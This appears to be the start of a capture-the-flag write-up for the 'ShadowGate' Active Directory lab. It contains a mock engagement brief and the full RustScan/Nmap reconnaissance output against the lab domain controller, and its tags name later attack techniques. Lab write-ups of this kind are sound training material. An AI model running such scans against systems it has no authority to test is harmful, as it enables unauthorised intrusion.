---
description: An easy active directory box
cover: ../.gitbook/assets/shadowgate-cover.png
coverY: 0
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - smb
  - asrep-roasting
  - esc-8
  - generic-write
---

# ShadowGate

{% embed url="https://www.hacksmarter.org/courses/e7586073-d447-41db-8f8e-6bd22576556d/" %}

## Objective

**ShadowGate** recently completed a corporate acquisition that significantly expanded its internal network, user base, and application footprint. Several business-critical systems were migrated and consolidated under tight operational deadlines to minimize downtime and maintain service continuity.

While functional validation was completed, the organization deferred a comprehensive security assessment due to delivery pressure and staffing constraints. Leadership has since requested an independent penetration test to validate the security posture of the newly created environment and identify any material risk before the next audit cycle.

The assessment will evaluate whether a motivated attacker with standard network access could compromise sensitive systems, escalate privileges, or move laterally within the enterprise environment.

The Hack Smarter team has been authorized to perform a black box internal penetration test against the ShadowGate environment.

## Initial Access

The client has provided you with VPN access to their internal network, but no credentials.

## Enumeration

### Rustscan

```
└─# rustscan -a 10.1.25.167 -- -sC -sV -Pn -oA Nmap/
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Port scanning: Making networking exciting since... whenever.

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.25.167:53
Open 10.1.25.167:80
Open 10.1.25.167:88
Open 10.1.25.167:139
Open 10.1.25.167:135
Open 10.1.25.167:389
Open 10.1.25.167:445
Open 10.1.25.167:464
Open 10.1.25.167:593
Open 10.1.25.167:636
Open 10.1.25.167:3268
Open 10.1.25.167:3269
Open 10.1.25.167:3389
Open 10.1.25.167:5985
Open 10.1.25.167:9389
Open 10.1.25.167:49664
Open 10.1.25.167:49667
Open 10.1.25.167:49668
Open 10.1.25.167:62773
Open 10.1.25.167:62771
Open 10.1.25.167:62783
Open 10.1.25.167:62798
Open 10.1.25.167:62815
Open 10.1.25.167:62828
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV -Pn -oA Nmap/" on ip 10.1.25.167
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 17:36 +0530
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 17:36
Completed NSE at 17:36, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 17:36
Completed NSE at 17:36, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 17:36
Completed NSE at 17:36, 0.00s elapsed
mass_dns: Using DNS server 127.0.2.2
mass_dns: Using DNS server 127.0.2.3
Initiating Parallel DNS resolution of 1 host. at 17:36
Completed Parallel DNS resolution of 1 host. at 17:36, 0.00s elapsed
Initiating SYN Stealth Scan at 17:36
Scanning DC01.shadow.gate (10.1.25.167) [24 ports]
Discovered open port 80/tcp on 10.1.25.167
Discovered open port 139/tcp on 10.1.25.167
Discovered open port 135/tcp on 10.1.25.167
Discovered open port 53/tcp on 10.1.25.167
Discovered open port 3389/tcp on 10.1.25.167
Discovered open port 3269/tcp on 10.1.25.167
Discovered open port 62828/tcp on 10.1.25.167
Discovered open port 389/tcp on 10.1.25.167
Discovered open port 9389/tcp on 10.1.25.167
Discovered open port 445/tcp on 10.1.25.167
Discovered open port 62783/tcp on 10.1.25.167
Discovered open port 49667/tcp on 10.1.25.167
Discovered open port 62771/tcp on 10.1.25.167
Discovered open port 49668/tcp on 10.1.25.167
Discovered open port 49664/tcp on 10.1.25.167
Discovered open port 5985/tcp on 10.1.25.167
Discovered open port 62798/tcp on 10.1.25.167
Discovered open port 62815/tcp on 10.1.25.167
Discovered open port 88/tcp on 10.1.25.167
Discovered open port 593/tcp on 10.1.25.167
Discovered open port 3268/tcp on 10.1.25.167
Discovered open port 636/tcp on 10.1.25.167
Discovered open port 464/tcp on 10.1.25.167
Discovered open port 62773/tcp on 10.1.25.167
Completed SYN Stealth Scan at 17:36, 0.51s elapsed (24 total ports)
Initiating Service scan at 17:36
Scanning 24 services on DC01.shadow.gate (10.1.25.167)
Completed Service scan at 17:37, 63.96s elapsed (24 services on 1 host)
NSE: Script scanning 10.1.25.167.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 17:37
Completed NSE at 17:37, 20.57s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 17:37
Completed NSE at 17:37, 3.56s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 17:37
Completed NSE at 17:37, 0.00s elapsed
Nmap scan report for DC01.shadow.gate (10.1.25.167)
Host is up, received user-set (0.24s latency).
Scanned at 2026-12-05 17:36:17 IST for 89s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-05 12:06:24Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadow.gate, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.shadow.gate
| Issuer: commonName=shadow-DC01-CA/domainComponent=shadow
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-05T11:52:14
| Not valid after:  2027-12-05T11:52:14
| MD5:     eb60 2d80 159f ea41 d4a5 eb9f 00c9 dedc
| SHA-1:   8ad7 2b0f c9cd 4e01 118e 6338 8f50 4fb0 d5be 05df
| SHA-256: cddd 83e9 a8ad a0c4 149d 34be 8989 dfd3 8297 409f 2404 6b66 1cd7 c9ae dabc f320
| -----BEGIN CERTIFICATE-----
| MIIGLDCCBRSgAwIBAgITIAAAAAOoWQ4/Pl/V7AAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBHMRQwEgYKCZImiZPyLGQBGRYEZ2F0ZTEWMBQGCgmSJomT8ixkARkWBnNoYWRv
| dzEXMBUGA1UEAxMOc2hhZG93LURDMDEtQ0EwHhcNMjYxMjA1MTE1MjE0WhcNMjcx
| MjA1MTE1MjE0WjAbMRkwFwYDVQQDExBEQzAxLnNoYWRvdy5nYXRlMIIBIjANBgkq
| hkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwMgV+ollonP8MyFJVwj73ZHjcYpCX0IT
| vqRTwnxXDhBDzo4h8KlgUeuWO+v6nBSahMqiOj4ade/LBJRWnLeRpspF7yl/MzYH
| J/BGPml1T0lPImnnveoAZsHbaHDJ9vFWIQuj5x6NQHfi0cfHcbLYV3rOBkAxLsPa
| /wynmJdzLYt2828miOwFdbSHPR0b1+VyhKDHBO8EHf81eV1XIOX6x/y4IDLWi5Ca
| cSFOl2ykTXc5/O/lNBaq9YXhlGUWS2Rmii1YKslRT/zyklI0EPOdDGZzle633ajb
| VDwa3mdCuW1GMCvtP1wigHEeFrREBKu0grgD6A8VjgMe7Hn+j5sZwQIDAQABo4ID
| OzCCAzcwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBDAG8AbgB0AHIAbwBs
| AGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcDATAOBgNVHQ8BAf8E
| BAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgICAIAwDgYIKoZIhvcN
| AwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJYIZIAWUDBAECMAsG
| CWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzBOBgkrBgEEAYI3GQIEQTA/
| oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMjQzNDkzOTMwLTExMTM0NjQ3MDUt
| MzAxMjc3MTU4Ni0xMDAwMDwGA1UdEQQ1MDOgHwYJKwYBBAGCNxkBoBIEEAZyqfkf
| FP1Msa3Whc5KuzuCEERDMDEuc2hhZG93LmdhdGUwHQYDVR0OBBYEFEq60yWHHd2H
| xQGgVBT7QLXmTKKiMB8GA1UdIwQYMBaAFKXXvbWH2oA25FZGZwnxvGck9upEMIHJ
| BgNVHR8EgcEwgb4wgbuggbiggbWGgbJsZGFwOi8vL0NOPXNoYWRvdy1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9c2hhZG93LERDPWdhdGU/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIHABggrBgEFBQcBAQSBszCBsDCBrQYIKwYBBQUHMAKGgaBsZGFw
| Oi8vL0NOPXNoYWRvdy1EQzAxLUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBT
| ZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPXNoYWRvdyxE
| Qz1nYXRlP2NBQ2VydGlmaWNhdGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0
| aW9uQXV0aG9yaXR5MA0GCSqGSIb3DQEBCwUAA4IBAQAslVDsj8uqSc/zrfNMj7Qr
| VtV8gX442vne6pQs6Al0yaVvNp0WhiJThI4OPbSashU/uqnadnAAvgSZndvD2q4J
| o0cCbsYr0+smXYEk4siEDVlTiuCoit6JkFseXVfhFQcc7LQ3JFkxmmdnMi8gEyyG
| cgOE7CJzFSBf2/zpf9nIMcVvBKKcLlbDyYYaz1Y1gATELACzw0IB6e+YC8B9cLFY
| urf5LpxI0gIe7OTNZOGSOKSfTiFlmsG7oCpPhFjd9GsOPJzbkcO1SwPSAM12FkWT
| DnZFuUXwjRcOcKDCr9powLZcDSFPQvA0XA5CoNKfRWZOlPPZqLB3PZndkYFas2Bn
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadow.gate, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.shadow.gate
| Issuer: commonName=shadow-DC01-CA/domainComponent=shadow
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-05T11:52:14
| Not valid after:  2027-12-05T11:52:14
| MD5:     eb60 2d80 159f ea41 d4a5 eb9f 00c9 dedc
| SHA-1:   8ad7 2b0f c9cd 4e01 118e 6338 8f50 4fb0 d5be 05df
| SHA-256: cddd 83e9 a8ad a0c4 149d 34be 8989 dfd3 8297 409f 2404 6b66 1cd7 c9ae dabc f320
| -----BEGIN CERTIFICATE-----
| MIIGLDCCBRSgAwIBAgITIAAAAAOoWQ4/Pl/V7AAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBHMRQwEgYKCZImiZPyLGQBGRYEZ2F0ZTEWMBQGCgmSJomT8ixkARkWBnNoYWRv
| dzEXMBUGA1UEAxMOc2hhZG93LURDMDEtQ0EwHhcNMjYxMjA1MTE1MjE0WhcNMjcx
| MjA1MTE1MjE0WjAbMRkwFwYDVQQDExBEQzAxLnNoYWRvdy5nYXRlMIIBIjANBgkq
| hkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwMgV+ollonP8MyFJVwj73ZHjcYpCX0IT
| vqRTwnxXDhBDzo4h8KlgUeuWO+v6nBSahMqiOj4ade/LBJRWnLeRpspF7yl/MzYH
| J/BGPml1T0lPImnnveoAZsHbaHDJ9vFWIQuj5x6NQHfi0cfHcbLYV3rOBkAxLsPa
| /wynmJdzLYt2828miOwFdbSHPR0b1+VyhKDHBO8EHf81eV1XIOX6x/y4IDLWi5Ca
| cSFOl2ykTXc5/O/lNBaq9YXhlGUWS2Rmii1YKslRT/zyklI0EPOdDGZzle633ajb
| VDwa3mdCuW1GMCvtP1wigHEeFrREBKu0grgD6A8VjgMe7Hn+j5sZwQIDAQABo4ID
| OzCCAzcwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBDAG8AbgB0AHIAbwBs
| AGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcDATAOBgNVHQ8BAf8E
| BAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgICAIAwDgYIKoZIhvcN
| AwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJYIZIAWUDBAECMAsG
| CWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzBOBgkrBgEEAYI3GQIEQTA/
| oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMjQzNDkzOTMwLTExMTM0NjQ3MDUt
| MzAxMjc3MTU4Ni0xMDAwMDwGA1UdEQQ1MDOgHwYJKwYBBAGCNxkBoBIEEAZyqfkf
| FP1Msa3Whc5KuzuCEERDMDEuc2hhZG93LmdhdGUwHQYDVR0OBBYEFEq60yWHHd2H
| xQGgVBT7QLXmTKKiMB8GA1UdIwQYMBaAFKXXvbWH2oA25FZGZwnxvGck9upEMIHJ
| BgNVHR8EgcEwgb4wgbuggbiggbWGgbJsZGFwOi8vL0NOPXNoYWRvdy1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9c2hhZG93LERDPWdhdGU/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIHABggrBgEFBQcBAQSBszCBsDCBrQYIKwYBBQUHMAKGgaBsZGFw
| Oi8vL0NOPXNoYWRvdy1EQzAxLUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBT
| ZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPXNoYWRvdyxE
| Qz1nYXRlP2NBQ2VydGlmaWNhdGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0
| aW9uQXV0aG9yaXR5MA0GCSqGSIb3DQEBCwUAA4IBAQAslVDsj8uqSc/zrfNMj7Qr
| VtV8gX442vne6pQs6Al0yaVvNp0WhiJThI4OPbSashU/uqnadnAAvgSZndvD2q4J
| o0cCbsYr0+smXYEk4siEDVlTiuCoit6JkFseXVfhFQcc7LQ3JFkxmmdnMi8gEyyG
| cgOE7CJzFSBf2/zpf9nIMcVvBKKcLlbDyYYaz1Y1gATELACzw0IB6e+YC8B9cLFY
| urf5LpxI0gIe7OTNZOGSOKSfTiFlmsG7oCpPhFjd9GsOPJzbkcO1SwPSAM12FkWT
| DnZFuUXwjRcOcKDCr9powLZcDSFPQvA0XA5CoNKfRWZOlPPZqLB3PZndkYFas2Bn
|_-----END CERTIFICATE-----
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadow.gate, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.shadow.gate
| Issuer: commonName=shadow-DC01-CA/domainComponent=shadow
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-05T11:52:14
| Not valid after:  2027-12-05T11:52:14
| MD5:     eb60 2d80 159f ea41 d4a5 eb9f 00c9 dedc
| SHA-1:   8ad7 2b0f c9cd 4e01 118e 6338 8f50 4fb0 d5be 05df
| SHA-256: cddd 83e9 a8ad a0c4 149d 34be 8989 dfd3 8297 409f 2404 6b66 1cd7 c9ae dabc f320
| -----BEGIN CERTIFICATE-----
| MIIGLDCCBRSgAwIBAgITIAAAAAOoWQ4/Pl/V7AAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBHMRQwEgYKCZImiZPyLGQBGRYEZ2F0ZTEWMBQGCgmSJomT8ixkARkWBnNoYWRv
| dzEXMBUGA1UEAxMOc2hhZG93LURDMDEtQ0EwHhcNMjYxMjA1MTE1MjE0WhcNMjcx
| MjA1MTE1MjE0WjAbMRkwFwYDVQQDExBEQzAxLnNoYWRvdy5nYXRlMIIBIjANBgkq
| hkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwMgV+ollonP8MyFJVwj73ZHjcYpCX0IT
| vqRTwnxXDhBDzo4h8KlgUeuWO+v6nBSahMqiOj4ade/LBJRWnLeRpspF7yl/MzYH
| J/BGPml1T0lPImnnveoAZsHbaHDJ9vFWIQuj5x6NQHfi0cfHcbLYV3rOBkAxLsPa
| /wynmJdzLYt2828miOwFdbSHPR0b1+VyhKDHBO8EHf81eV1XIOX6x/y4IDLWi5Ca
| cSFOl2ykTXc5/O/lNBaq9YXhlGUWS2Rmii1YKslRT/zyklI0EPOdDGZzle633ajb
| VDwa3mdCuW1GMCvtP1wigHEeFrREBKu0grgD6A8VjgMe7Hn+j5sZwQIDAQABo4ID
| OzCCAzcwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBDAG8AbgB0AHIAbwBs
| AGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcDATAOBgNVHQ8BAf8E
| BAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgICAIAwDgYIKoZIhvcN
| AwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJYIZIAWUDBAECMAsG
| CWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzBOBgkrBgEEAYI3GQIEQTA/
| oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMjQzNDkzOTMwLTExMTM0NjQ3MDUt
| MzAxMjc3MTU4Ni0xMDAwMDwGA1UdEQQ1MDOgHwYJKwYBBAGCNxkBoBIEEAZyqfkf
| FP1Msa3Whc5KuzuCEERDMDEuc2hhZG93LmdhdGUwHQYDVR0OBBYEFEq60yWHHd2H
| xQGgVBT7QLXmTKKiMB8GA1UdIwQYMBaAFKXXvbWH2oA25FZGZwnxvGck9upEMIHJ
| BgNVHR8EgcEwgb4wgbuggbiggbWGgbJsZGFwOi8vL0NOPXNoYWRvdy1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9c2hhZG93LERDPWdhdGU/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIHABggrBgEFBQcBAQSBszCBsDCBrQYIKwYBBQUHMAKGgaBsZGFw
| Oi8vL0NOPXNoYWRvdy1EQzAxLUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBT
| ZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPXNoYWRvdyxE
| Qz1nYXRlP2NBQ2VydGlmaWNhdGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0
| aW9uQXV0aG9yaXR5MA0GCSqGSIb3DQEBCwUAA4IBAQAslVDsj8uqSc/zrfNMj7Qr
| VtV8gX442vne6pQs6Al0yaVvNp0WhiJThI4OPbSashU/uqnadnAAvgSZndvD2q4J
| o0cCbsYr0+smXYEk4siEDVlTiuCoit6JkFseXVfhFQcc7LQ3JFkxmmdnMi8gEyyG
| cgOE7CJzFSBf2/zpf9nIMcVvBKKcLlbDyYYaz1Y1gATELACzw0IB6e+YC8B9cLFY
| urf5LpxI0gIe7OTNZOGSOKSfTiFlmsG7oCpPhFjd9GsOPJzbkcO1SwPSAM12FkWT
| DnZFuUXwjRcOcKDCr9powLZcDSFPQvA0XA5CoNKfRWZOlPPZqLB3PZndkYFas2Bn
|_-----END CERTIFICATE-----
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadow.gate, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.shadow.gate
| Issuer: commonName=shadow-DC01-CA/domainComponent=shadow
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-05T11:52:14
| Not valid after:  2027-12-05T11:52:14
| MD5:     eb60 2d80 159f ea41 d4a5 eb9f 00c9 dedc
| SHA-1:   8ad7 2b0f c9cd 4e01 118e 6338 8f50 4fb0 d5be 05df
| SHA-256: cddd 83e9 a8ad a0c4 149d 34be 8989 dfd3 8297 409f 2404 6b66 1cd7 c9ae dabc f320
| -----BEGIN CERTIFICATE-----
| MIIGLDCCBRSgAwIBAgITIAAAAAOoWQ4/Pl/V7AAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBHMRQwEgYKCZImiZPyLGQBGRYEZ2F0ZTEWMBQGCgmSJomT8ixkARkWBnNoYWRv
| dzEXMBUGA1UEAxMOc2hhZG93LURDMDEtQ0EwHhcNMjYxMjA1MTE1MjE0WhcNMjcx
| MjA1MTE1MjE0WjAbMRkwFwYDVQQDExBEQzAxLnNoYWRvdy5nYXRlMIIBIjANBgkq
| hkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAwMgV+ollonP8MyFJVwj73ZHjcYpCX0IT
| vqRTwnxXDhBDzo4h8KlgUeuWO+v6nBSahMqiOj4ade/LBJRWnLeRpspF7yl/MzYH
| J/BGPml1T0lPImnnveoAZsHbaHDJ9vFWIQuj5x6NQHfi0cfHcbLYV3rOBkAxLsPa
| /wynmJdzLYt2828miOwFdbSHPR0b1+VyhKDHBO8EHf81eV1XIOX6x/y4IDLWi5Ca
| cSFOl2ykTXc5/O/lNBaq9YXhlGUWS2Rmii1YKslRT/zyklI0EPOdDGZzle633ajb
| VDwa3mdCuW1GMCvtP1wigHEeFrREBKu0grgD6A8VjgMe7Hn+j5sZwQIDAQABo4ID
| OzCCAzcwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBDAG8AbgB0AHIAbwBs
| AGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcDATAOBgNVHQ8BAf8E
| BAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgICAIAwDgYIKoZIhvcN
| AwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJYIZIAWUDBAECMAsG
| CWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzBOBgkrBgEEAYI3GQIEQTA/
| oD0GCisGAQQBgjcZAgGgLwQtUy0xLTUtMjEtMjQzNDkzOTMwLTExMTM0NjQ3MDUt
| MzAxMjc3MTU4Ni0xMDAwMDwGA1UdEQQ1MDOgHwYJKwYBBAGCNxkBoBIEEAZyqfkf
| FP1Msa3Whc5KuzuCEERDMDEuc2hhZG93LmdhdGUwHQYDVR0OBBYEFEq60yWHHd2H
| xQGgVBT7QLXmTKKiMB8GA1UdIwQYMBaAFKXXvbWH2oA25FZGZwnxvGck9upEMIHJ
| BgNVHR8EgcEwgb4wgbuggbiggbWGgbJsZGFwOi8vL0NOPXNoYWRvdy1EQzAxLUNB
| LENOPURDMDEsQ049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9c2hhZG93LERDPWdhdGU/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIHABggrBgEFBQcBAQSBszCBsDCBrQYIKwYBBQUHMAKGgaBsZGFw
| Oi8vL0NOPXNoYWRvdy1EQzAxLUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBT
| ZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPXNoYWRvdyxE
| Qz1nYXRlP2NBQ2VydGlmaWNhdGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0
| aW9uQXV0aG9yaXR5MA0GCSqGSIb3DQEBCwUAA4IBAQAslVDsj8uqSc/zrfNMj7Qr
| VtV8gX442vne6pQs6Al0yaVvNp0WhiJThI4OPbSashU/uqnadnAAvgSZndvD2q4J
| o0cCbsYr0+smXYEk4siEDVlTiuCoit6JkFseXVfhFQcc7LQ3JFkxmmdnMi8gEyyG
| cgOE7CJzFSBf2/zpf9nIMcVvBKKcLlbDyYYaz1Y1gATELACzw0IB6e+YC8B9cLFY
| urf5LpxI0gIe7OTNZOGSOKSfTiFlmsG7oCpPhFjd9GsOPJzbkcO1SwPSAM12FkWT
| DnZFuUXwjRcOcKDCr9powLZcDSFPQvA0XA5CoNKfRWZOlPPZqLB3PZndkYFas2Bn
|_-----END CERTIFICATE-----
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Issuer: commonName=DC01.shadow.gate
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-04T12:01:13
| Not valid after:  2027-06-05T12:01:13
| MD5:     b6cd f840 cb5e 5b36 7ed5 5eb6 b8b1 75a6
| SHA-1:   0586 c0fe 64a8 5804 5f89 89de 15fd 50c8 203a d68a
| SHA-256: 0e13 ad19 1a90 ce22 0211 1ab2 6794 12db 8fa9 f031 c39d 55e1 1523 0a9d 5a48 4e07
| -----BEGIN CERTIFICATE-----
| MIIC5DCCAcygAwIBAgIQP/pJ0PMqE5RElqDFR8BS7DANBgkqhkiG9w0BAQsFADAb
| MRkwFwYDVQQDExBEQzAxLnNoYWRvdy5nYXRlMB4XDTI2MTIwNDEyMDExM1oXDTI3
| MDYwNTEyMDExM1owGzEZMBcGA1UEAxMQREMwMS5zaGFkb3cuZ2F0ZTCCASIwDQYJ
| KoZIhvcNAQEBBQADggEPADCCAQoCggEBAL414TrbM+J1VDC+FZphd6+52VJR3Eij
| 4z+trP0SJ08sp3mrde6yo5DEbqfws7K3x+W0/8yuvz91Uf1Px/4AF39UIFBPh1O0
| 8dL+j6rNmO+zMNCva8Ft4C6Q/ha00/ROUmsc8WjhJlXYEOx42Io0hnz7Khpa4t4V
| yqZ99DFuo0/VZCPKu8S8epsNwHPzT05hi7gEJIfScxwhjrXl5dMSWT6s1Vh/9lnW
| 1YlshRY6T3Ch9HJqFBM7YHLdKW2zFlBwrbOXNakHm9vyD5/ma8sW0EELChzQRfGL
| RDLK2LB9sfQjjdbI8BxZuq0YU6CoTSXDMBjFEWlm48au+0vHApRdJNkCAwEAAaMk
| MCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqGSIb3DQEB
| CwUAA4IBAQBxef7k26yTeuMLoBbg23dcuJr1LgERjDJkCVLs6uHnkHh2jrLBUYkk
| kbwvzEgFKYKLE8kzf0f3ueIWp4jS0udeGNTN+/nwcpqK5WaV/yk2nACDWIa/z61+
| yaI6TEfsDD+PXVHnYf6XOkeUP/+fqPnnTLPqVNN4+P8EhHtxVGy9oAusHrY+47r+
| TEQoQOYdId7vvN9ywFXhiKF+s1QoUBxVv7N1Jk6a7aX7HTTiBhSmYkPFVBTVurDX
| sXC0ocF0nMGK5rCXdy9DqFeljHN2LtkAYgn+XNNY9cOCF9sUxCEj89QtCPabN1Mb
| gdDg9S9Az3+xJE1VTXHBgjreG7WwQ/ee
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-05T12:07:42+00:00; -1s from scanner time.
| rdp-ntlm-info:
|   Target_Name: SHADOW
|   NetBIOS_Domain_Name: SHADOW
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: shadow.gate
|   DNS_Computer_Name: DC01.shadow.gate
